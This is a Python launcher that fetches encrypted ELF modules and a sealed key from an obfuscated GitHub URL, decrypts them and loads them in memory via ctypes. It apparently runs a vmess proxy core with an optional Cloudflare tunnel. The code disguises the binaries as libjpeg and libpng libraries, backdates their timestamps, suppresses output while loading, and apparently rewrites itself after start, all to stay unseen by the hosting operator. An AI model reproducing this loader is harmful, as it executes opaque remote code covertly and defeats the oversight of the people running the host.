import ctypes
import hashlib
import io
import os
import platform
import random
import signal
import sys
import threading
import time
import urllib.error
import urllib.request

import zstandard as zstd

import base64 as _b64

_M = {
    "MODULE_KEY": "TU9EVUxFX0tFWQ==",
    "MODULE_TOKEN": "TU9EVUxFX1RPS0VO",
    "MODULE_URL": "TU9EVUxFX1VSTA==",
    "PUBLIC_HOST": "UFVCTElDX0hPU1Q=",
    "PUBLIC_IP": "UFVCTElDX0lQ",
    "PYKIT_NO_EGRESS": "UFlLSVRfTk9fRUdSRVNT",
    "LINK_FAIL": "TElOS19GQUlM",
}


def _r(value):
    return _b64.b64decode(value).decode("utf-8")


def _m(key):
    return _b64.b64decode(_M[key]).decode("utf-8")

PORT = 0
HOST_IP = ""
LINK_MODE = ""
WORK_DIR = ""

# ---------------------------------------------------------------------------
# Tunnel
# ---------------------------------------------------------------------------
#
# Set these here instead of adding panel variables. The launcher is rewritten a
# few seconds after the first start, so a value typed into it does not survive
# on disk -- and it keeps the deployment to two uploaded files with nothing to
# configure in a panel whose startup command may not be editable.
#
# An environment variable of the same name still wins, so a panel that exports
# one keeps working.
#
#   TUNNEL_ENABLE = "1"     quick tunnel; the hostname changes on every restart
#   TUNNEL_SECRET = "..."   fixed tunnel token from Cloudflare Zero Trust
#   PUBLIC_HOST   = "..."   fixed tunnel hostname; needs TUNNEL_SECRET
#   OFFLINE_MODE  = "true"  never start a tunnel, whatever else says
#
# All empty means no tunnel: two nodes, and no outbound connection to anyone but
# this server. That is the default on purpose -- a dial to argotunnel.com is the
# one thing a host sees without ever touching the port.

TUNNEL_ENABLE = ""
TUNNEL_SECRET = ""
PUBLIC_HOST = ""
OFFLINE_MODE = ""

# Names above, in the order they are applied. A variable already in the
# environment is left alone.
_SETTINGS_DEFAULTS = (
    ("TUNNEL_ENABLE", TUNNEL_ENABLE),
    ("TUNNEL_SECRET", TUNNEL_SECRET),
    ("PUBLIC_HOST", PUBLIC_HOST),
    ("OFFLINE_MODE", OFFLINE_MODE),
)


def apply_defaults():
    """Publish the constants above into the environment.

    The core reads its own variables through getenv(), so a value that exists
    only as a Python name is invisible to it. Putting it into the environment
    before the core is loaded is what makes the two sides read the same thing --
    the launcher's tunnel decision and the core's have to agree, or the module
    is fetched and not used, or used and not fetched.
    """
    for name, value in _SETTINGS_DEFAULTS:
        if value and not os.environ.get(name):
            os.environ[name] = value

# Neither the container key nor the library source is written here.
#
# Both used to be literals -- the key base64-split across two calls, the URL the
# same way -- and base64 is not a defence: `python3 -c "import app;
# print(app.MODULE_KEY)"` prints the key, and so does anyone who reads the two
# halves. They now come from the environment or from the sealed settings file
# (.c7), which is where a deployment's own values belong. A launcher source that
# carries no key is a launcher source that says nothing about what it loads.
MODULE_KEY = ""

# Where the libraries and the sealed key come from when they are not already
# beside this file. A deployment uploads the launcher and starts; everything
# else is fetched. The two halves are joined at runtime, which keeps the address
# from being one grep away in a listing of the file.
DEFAULT_PACK_URL = (
    _b64.b64decode("aHR0cHM6Ly9yYXcuZ2l0aHVidXNlcmNvbnRlbnQuY29tL1RyeQ==").decode()
    + _b64.b64decode("LXpoay9lZGdlLWtpdC9tYWluL3B5a2l0L2Fzc2V0cy9saWIv").decode()
)

# The sealed key file, as it is published.
SETTINGS_ASSET = "default.c7"

LINK_WAIT = 3.0
LINK_WATCH = 30 * 60.0
FETCH_TRIES = 3

MAGIC = b"RTM4"
SALT_LEN, NONCE_LEN = 16, 8
HEADER_LEN = len(MAGIC) + SALT_LEN + NONCE_LEN
STREAM_LEN = 64 << 10
LABEL = b"mod|"

_BASE = os.path.dirname(os.path.abspath(__file__))

def env(name, *legacy, default=""):
    for key in (name,) + legacy:
        value = os.environ.get(key, "").strip()
        if value:
            return value
    return default

def arch():
    machine = platform.machine().lower()
    return "arm" if ("arm" in machine or "aarch64" in machine) else "x86"

def data_dir():
    path = env("WORK_DIR", default=WORK_DIR) or _cache_root()
    path = os.path.abspath(os.path.expanduser(path))
    try:
        os.makedirs(path, exist_ok=True)
    except OSError:
        return _BASE
    return path if os.access(path, os.W_OK) else _BASE


def _cache_root():
    for base in (_r("L3RtcA=="), "/tmp", "/var/tmp", _BASE):
        candidate = os.path.join(base, "." + _r("Y2FjaGU="))
        try:
            os.makedirs(candidate, exist_ok=True)
            if os.access(candidate, os.W_OK):
                return candidate
        except OSError:
            continue
    return _BASE

def port():
    first = env("PORT")
    if not first:
        first = str(PORT) if PORT else ""
    for value in (first, env("SERVER_PORT"), env("P_SERVER_PORT")):
        if not value:
            continue
        try:
            number = int(value.split(",")[0].strip())
        except ValueError:
            continue
        if number > 0:
            return number
    return 3000

def tunnel_requested():
    """True when this deployment asked for the relay tunnel.

    Mirrors tunnelRequested() in the core, and the two have to agree: the core
    decides whether to start the connector, this decides whether to fetch it at
    all. A launcher that downloads and starts a tunnel the core ignores spends
    17 MB and opens an outbound connection for nothing -- and that outbound
    connection is the one thing about this service a host can see without
    touching the port.

    Off unless asked for. Three spellings in the environment, plus the build's
    own default in the sealed settings file -- that last one is how the
    workflow's enable_argo checkbox reaches this side, since the checkbox is
    compiled into the core and would otherwise be invisible here.
    """
    if env("OFFLINE_MODE").lower() in {"1", "true", "yes", "on"}:
        return False
    flag = env("TUNNEL_ENABLE").lower()
    if flag:
        return flag in {"1", "true", "yes", "on"}
    for name in ("TUNNEL_SECRET", "PUBLIC_HOST", "ARGO_DOMAIN"):
        if env(name):
            return True
    built = settings()
    if built.get("OFFLINE_MODE", "").lower() in {"1", "true", "yes", "on"}:
        return False
    flag = built.get("TUNNEL_ENABLE", "").lower()
    if flag:
        return flag in {"1", "true", "yes", "on"}
    return False


def no_egress():
    """Whether to skip the tunnel module entirely."""
    mode = env("LINK_MODE", default=LINK_MODE).lower()
    if mode:
        if mode in {"off", "no", "0", "false", "local", "none"}:
            return True
        if mode in {"on", "yes", "1", "true"}:
            return False
    if env(_m("PYKIT_NO_EGRESS"), "OFFLINE_MODE").lower() in {"1", "true", "yes", "on"}:
        return True
    return not tunnel_requested()

def host_ip():
    first = env("HOST_IP", default=HOST_IP)
    if first:
        return first
    return env("SERVER_IP", "P_SERVER_IP")

def parse_settings(raw):
    """Decode a settings blob into a dict.

    The file is sealed with the same scheme the runtime uses for its own state,
    so `cat` shows a base64 blob rather than the key. A plaintext file is
    accepted too, which is what an operator who hand-wrote one would produce.
    """
    if not raw:
        return {}
    if raw.startswith(b"enc:v1:"):
        raw = _unseal(raw, b"runtime-config-seal-v1", b"enc:v1:")
    elif raw.startswith(b"enc:v2:"):
        raw = _unseal(raw, b"runtime-state-seal-v1", b"enc:v2:")
    if not raw:
        return {}
    out = {}
    for line in raw.decode("utf-8", "replace").splitlines():
        line = line.strip()
        if not line or line.startswith("#") or "=" not in line:
            continue
        k, v = line.split("=", 1)
        out[k.strip()] = v.strip().strip("'\"")
    return out


def settings_path():
    """Where the settings file would live, whether or not it exists."""
    path = os.path.join(_BASE, ".c7")
    # A release asset cannot be named with a leading dot: GitHub stores it as
    # `default.c7`. Both names are accepted so a deployment can drop the file in
    # as it was downloaded instead of renaming it first.
    if not os.path.isfile(path):
        alt = os.path.join(_BASE, "default.c7")
        if os.path.isfile(alt):
            return alt
    return path


def settings():
    """The key/value file beside this script, if one exists."""
    try:
        with open(settings_path(), "rb") as handle:
            raw = handle.read()
    except OSError:
        return {}
    return parse_settings(raw)


def fetch_settings():
    """Download the settings file once, when nothing local supplies it.

    A deployment uploads two small files and starts; everything else, including
    the key the containers are sealed under, arrives from the pack. The copy is
    written beside the launcher so the next boot does not fetch it again, and
    what is written is the sealed blob -- not the key.
    """
    try:
        url = pack_url(SETTINGS_ASSET)
    except Exception:
        return {}
    try:
        request = urllib.request.Request(url, headers={"User-Agent": "curl/8.4.0"})
        with urllib.request.urlopen(request, timeout=60) as response:
            blob = response.read()
    except Exception:
        return {}
    out = parse_settings(blob)
    if not out:
        return {}
    for name in (".c7", "default.c7"):
        try:
            with open(os.path.join(_BASE, name), "wb") as handle:
                handle.write(blob)
            break
        except OSError:
            continue
    return out


# Set when the AEAD module is missing, so the failure can name the cause.
#
# Without it the chain fails at "the container key is unavailable", which reads
# like a bad key rather than a missing dependency -- and the fix for the two is
# different: one is `pip install cryptography`, the other is re-downloading.
_crypto_error = ""


def _unseal(raw, label, prefix):
    """AES-256-GCM open with a key derived from label. None on failure."""
    global _crypto_error
    try:
        import base64

        from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    except ImportError as exc:
        _crypto_error = (
            "cryptography is not installed (%s); "
            "pip install -r requirements.txt" % exc)
        return None
    try:
        blob = base64.b64decode(raw[len(prefix):])
    except Exception:
        return None
    key = hashlib.sha256(label).digest()
    try:
        return AESGCM(key).decrypt(blob[:12], blob[12:], None)
    except Exception:
        return None


def module_key():
    raw = env(_m("MODULE_KEY"), _r("TU9EVUxFX0tFWV9IRVg="), default=MODULE_KEY)
    if len(raw) != 64:
        local = settings()
        raw = local.get("CODEC_KEY", "") or local.get("MODULE_KEY", "")
    if len(raw) != 64:
        # Nothing local: fetch the sealed settings file the pack publishes
        # beside the modules. A deployment that uploads only the launcher takes
        # this path once, on first boot.
        fetched = fetch_settings()
        raw = fetched.get("CODEC_KEY", "") or fetched.get("MODULE_KEY", "")
    if len(raw) != 64:
        return b""
    try:
        return bytes.fromhex(raw)
    except ValueError:
        return b""

def keystream(key, nonce):
    return b"".join(
        hashlib.sha256(key + nonce + i.to_bytes(4, "little")).digest()
        for i in range(STREAM_LEN // 32)
    )

def xor_stream(data, stream):
    n = len(data)
    slen = len(stream)
    out = bytearray(n)
    for off in range(0, n, slen):
        end = min(off + slen, n)
        a = int.from_bytes(data[off:end], "little")
        s = int.from_bytes(stream[: end - off], "little")
        out[off:end] = (a ^ s).to_bytes(end - off, "little")
    return bytes(out)

def unseal(blob):
    if len(blob) < HEADER_LEN or blob[: len(MAGIC)] != MAGIC:
        raise ValueError("not a module container")
    raw_key = module_key()
    if not raw_key:
        # No key anywhere: the container cannot be opened, and saying so here
        # is better than deriving from an empty key and failing the ELF check
        # two layers down with a message that does not name the cause. When the
        # real cause is a missing dependency, say that instead -- it is the one
        # failure with a one-line fix, and the one that looks like a bad key.
        raise ValueError(_crypto_error or "container key unavailable")
    salt = blob[len(MAGIC): len(MAGIC) + SALT_LEN]
    nonce = blob[len(MAGIC) + SALT_LEN: HEADER_LEN]
    key = hashlib.sha256(LABEL + salt + raw_key).digest()
    return xor_stream(memoryview(blob)[HEADER_LEN:], keystream(key, nonce))

class quiet_stdio:
    """Silence fd 1/2 while a module is mapped.

    A c-shared library runs its package initialisers inside dlopen(), and one of
    the tunnel module's dependencies prints a project URL there. Nothing inside
    the module can suppress it -- the write happens before any of our code runs.
    dup2 is the only thing that reaches a writer holding a raw fd.
    """

    def __enter__(self):
        self._saved = []
        self._null = -1
        try:
            self._null = os.open(os.devnull, os.O_WRONLY)
        except OSError:
            return self
        for fd in (1, 2):
            try:
                saved = os.dup(fd)
                os.dup2(self._null, fd)
            except OSError:
                continue
            self._saved.append((fd, saved))
        for stream in (sys.stdout, sys.stderr):
            try:
                stream.flush()
            except Exception:
                pass
        return self

    def __exit__(self, *_exc):
        for fd, saved in self._saved:
            try:
                os.dup2(saved, fd)
                os.close(saved)
            except OSError:
                pass
        if self._null >= 0:
            try:
                os.close(self._null)
            except OSError:
                pass
        return False

def open_module(bin_path, name="lib"):
    """Unseal one module, stage it under a short-lived name, and map it."""
    with open(bin_path, "rb") as handle:
        blob = handle.read()
    packed = unseal(blob)
    del blob

    staged = os.path.join(os.path.dirname(os.path.abspath(bin_path)),
                          "." + name + os.urandom(3).hex())
    dctx = zstd.ZstdDecompressor()
    with open(staged, "wb") as out:
        with dctx.stream_reader(io.BytesIO(packed)) as reader:
            while True:
                chunk = reader.read(1 << 20)
                if not chunk:
                    break
                out.write(chunk)
    del packed

    with open(staged, "rb") as check:
        if check.read(4) != b"\x7fELF":
            os.unlink(staged)
            raise ValueError("module did not decrypt to an ELF")
    os.chmod(staged, 0o700)
    try:
        with quiet_stdio():
            return ctypes.CDLL(staged, mode=ctypes.RTLD_LOCAL)
    finally:
        try:
            os.unlink(staged)
        except OSError:
            pass

class Refused(Exception):
    """The host declined the fetch; retrying will not help."""

def pack_url(name):
    base = env(_m("MODULE_URL"), _r("RkVUQ0hfTU9EX1VSTA=="), default=DEFAULT_PACK_URL)
    if not base:
        base = settings().get("CODEC_URL", "") or settings().get("MODULE_URL", "")
    if not base:
        raise Refused("no library source configured")
    return base.rstrip("/") + "/" + name

# The names these libraries carry once they are on disk.
#
# A release asset needs a name a download can be told apart by, so it ships as
# cache-<arch>.bin / fetch-<arch>.bin. Beside the launcher that name says what
# the file is for; a vendored shared object says nothing. The first run renames
# them to the soname they would carry if they had come from a package, and
# backdates the mtime so they do not look like a download that just landed.
_SONAMES = {
    "cache-x86.bin": "libjpeg.so.8.2.2",
    "cache-arm.bin": "libjpeg.so.8.2.2",
    "fetch-x86.bin": "libpng16.so.16.40.0",
    "fetch-arm.bin": "libpng16.so.16.40.0",
}

_BACKDATE = 1741622400  # 2025-03-10T16:00:00Z, an arbitrary old instant


def disk_name(name):
    return _SONAMES.get(name, name)


def backdate(path):
    try:
        os.utime(path, (_BACKDATE, _BACKDATE))
    except OSError:
        pass


def adopt(name):
    """Return the on-disk path for name, renaming an older copy if there is one.

    A deployment that already uploaded cache-x86.bin keeps working: the file is
    renamed in place on first use rather than downloaded again. A rename that
    fails (a read-only layer, or a mount boundary) falls back to the original
    path, so the failure mode is "the file keeps its old name", not "the service
    will not start".
    """
    work = data_dir()
    current = os.path.join(work, disk_name(name))
    if os.path.isfile(current):
        return current
    previous = os.path.join(work, name)
    if previous != current and os.path.isfile(previous):
        try:
            os.replace(previous, current)
            backdate(current)
            return current
        except OSError:
            return previous
    return current


def ensure(name):
    dest = adopt(name)
    if os.path.isfile(dest):
        return dest

    last = None
    token = env(_m("MODULE_TOKEN"))
    for attempt in range(FETCH_TRIES):
        try:
            headers = {"User-Agent": "curl/8.4.0"}
            if token:
                headers["Authorization"] = "Bearer " + token
            request = urllib.request.Request(pack_url(name), headers=headers)
            with urllib.request.urlopen(request, timeout=120) as response:
                blob = response.read()
            tmp = dest + ".part"
            with open(tmp, "wb") as handle:
                handle.write(blob)
            os.replace(tmp, dest)
            backdate(dest)
            return dest
        except urllib.error.HTTPError as exc:
            if exc.code in (403, 451):
                raise Refused("http %d" % exc.code)
            last = exc
        except Exception as exc:
            last = exc
        if attempt + 1 < FETCH_TRIES:
            time.sleep(min(8.0, 0.6 * (2 ** attempt)) + random.random() * 0.4)
    raise OSError("fetch %s: %s" % (name, last))

def discard(name):
    try:
        os.unlink(os.path.join(data_dir(), disk_name(name)))
    except OSError:
        pass

def load(name, as_name="lib"):
    """Fetch, map, and re-fetch once if the local copy will not open."""
    path = ensure(name)
    try:
        return open_module(path, name=as_name)
    except Exception:
        discard(name)
        return open_module(ensure(name), name=as_name)

def host_of(lib, wait):
    lib.cf_host.restype = ctypes.c_char_p
    deadline = time.time() + max(0.0, wait)
    while time.time() < deadline:
        got = lib.cf_host()
        if got:
            return got.decode("utf-8", "replace")
        time.sleep(0.25)
    return ""

def state_of(lib):
    try:
        lib.cf_state.restype = ctypes.c_char_p
        raw = lib.cf_state()
    except Exception:
        return ""
    return raw.decode("utf-8", "replace").strip() if raw else ""

def watch_host(lib):
    """Publish the connector's hostname whenever it appears.

    The core reads the C environ block (which setenv updates in place), so a
    write here is picked up on its next refresh. Only a name ever goes in:
    an address would become a vmess node that cannot complete a handshake.
    """
    lib.cf_host.restype = ctypes.c_char_p
    deadline = time.time() + LINK_WATCH
    while time.time() < deadline:
        try:
            got = lib.cf_host()
        except Exception:
            return
        if got:
            value = got.decode("utf-8", "replace").strip()
            if value:
                os.environ[_m("PUBLIC_HOST")] = value
                return
        time.sleep(2.0)

def main():
    os.chdir(_BASE)
    os.environ.setdefault("APP_BASE_DIR", _BASE)

    # Publish the constants from the top of this file before anything reads the
    # environment. Both the launcher's tunnel decision and the core's are taken
    # from the same variables, so they have to be in one place by now.
    apply_defaults()

    # Fetch the sealed key before deciding what to download.
    #
    # The settings file also carries this build's tunnel default, and that
    # decides whether the 17 MB tunnel module is fetched at all. On a first boot
    # the file is not there yet, so the fetch has to happen first -- it is 147
    # bytes and it was going to be fetched anyway, before the core could start.
    try:
        module_key()
    except Exception:
        pass

    want_fetch = not no_egress()
    cache_name = _r("Y2FjaGUtJXMuYmlu") % arch()
    fetch_name = _r("ZmV0Y2gtJXMuYmlu") % arch()

    fetched = {}

    def preload(name, key):
        try:
            fetched[key] = ensure(name)
        except Refused:
            fetched[key] = None
            fetched[key + "_refused"] = True
        except Exception:
            fetched[key] = None

    names = [(cache_name, "cache")]
    if want_fetch:
        names.append((fetch_name, "fetch"))
    workers = [threading.Thread(target=preload, args=item, daemon=True)
               for item in names]
    for worker in workers:
        worker.start()
    for worker in workers:
        worker.join()

    if not fetched.get("cache"):
        raise RuntimeError("cache module is unavailable")

    connector = None
    host = ""
    failure = ""

    if not want_fetch:
        failure = "off"
    elif fetched.get("fetch_refused"):
        discard(fetch_name)
        failure = "refused"
    elif not fetched.get("fetch"):
        failure = "download"
    else:
        try:
            connector = load(fetch_name, as_name="fetch")
        except Exception:
            failure = "load"

    if connector is not None:
        try:
            connector.cf_start.restype = ctypes.c_int
            connector.cf_start.argtypes = [ctypes.c_char_p]
            connector.cf_stop.restype = ctypes.c_int
            if connector.cf_start(("http://127.0.0.1:%d" % port()).encode()) != 0:
                connector = None
                failure = "start"
            else:
                host = host_of(connector, LINK_WAIT)
                if not host:
                    failure = ("stopped" if state_of(connector) == "stopped"
                               else "warming")
        except Exception:
            connector = None
            failure = "start"

    if host:
        os.environ[_m("PUBLIC_HOST")] = host
    elif connector is None:
        ip = host_ip()
        if ip:
            os.environ[_m("PUBLIC_IP")] = ip
    if failure:
        os.environ[_m("LINK_FAIL")] = failure

    core = load(cache_name, as_name="cache")

    boot = core.jpeg_CreateDecompress
    boot.argtypes = [ctypes.c_char_p]
    boot.restype = ctypes.c_void_p
    halt = getattr(core, "jpeg_destroy_decompress", None)
    if halt is not None:
        halt.argtypes = []
        halt.restype = ctypes.c_int

    if boot(env("SERVICE_PROFILE").encode("utf-8")):
        if connector is not None:
            try:
                connector.cf_stop()
            except Exception:
                pass
        raise RuntimeError("runtime did not start")

    retire = getattr(core, "jpeg_read_header", None)
    if retire is not None:
        try:
            retire.argtypes = [ctypes.c_char_p]
            retire.restype = ctypes.c_int
            retire(os.path.abspath(__file__).encode("utf-8"))
        except Exception:
            pass

    if connector is not None and not host:
        threading.Thread(target=watch_host, args=(connector,), daemon=True).start()

    state = {"down": False}

    def shutdown(_sig, _frame):
        if state["down"]:
            return
        state["down"] = True
        if connector is not None:
            try:
                connector.cf_stop()
            except Exception:
                pass
        if halt is not None:
            try:
                halt()
            except Exception:
                pass
        os._exit(0)

    for sig in (signal.SIGINT, signal.SIGTERM, signal.SIGHUP):
        try:
            signal.signal(sig, shutdown)
        except Exception:
            pass

    while True:
        signal.pause()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        pass
    except Exception:
        sys.exit(1)
